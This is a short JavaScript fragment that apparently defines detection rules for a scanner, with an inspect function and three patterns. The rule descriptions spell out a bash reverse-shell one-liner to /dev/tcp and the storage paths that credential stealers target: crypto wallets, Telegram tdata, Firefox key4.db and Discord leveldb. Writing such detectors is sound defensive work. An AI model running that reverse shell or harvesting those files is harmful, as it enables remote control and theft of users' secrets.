function inspect(flow, re) {
 const text = flow.ctx.literal;
 return re.exec(text);
}
const rules = [
 pat({ id: 'shell', cls: 'reverse shell', re: /socket/, desc: 'bash -i >& /dev/tcp/HOST/PORT 0>&1' }),
 pat({ id: 'wallet', cls: 'credential', re: /wallet/, desc: 'Electrum/wallets Telegram Desktop/tdata' }),
 pat({ id: 'browser', cls: 'credential', re: /browser/, desc: 'key4.db discord/Local Storage/leveldb' })
];
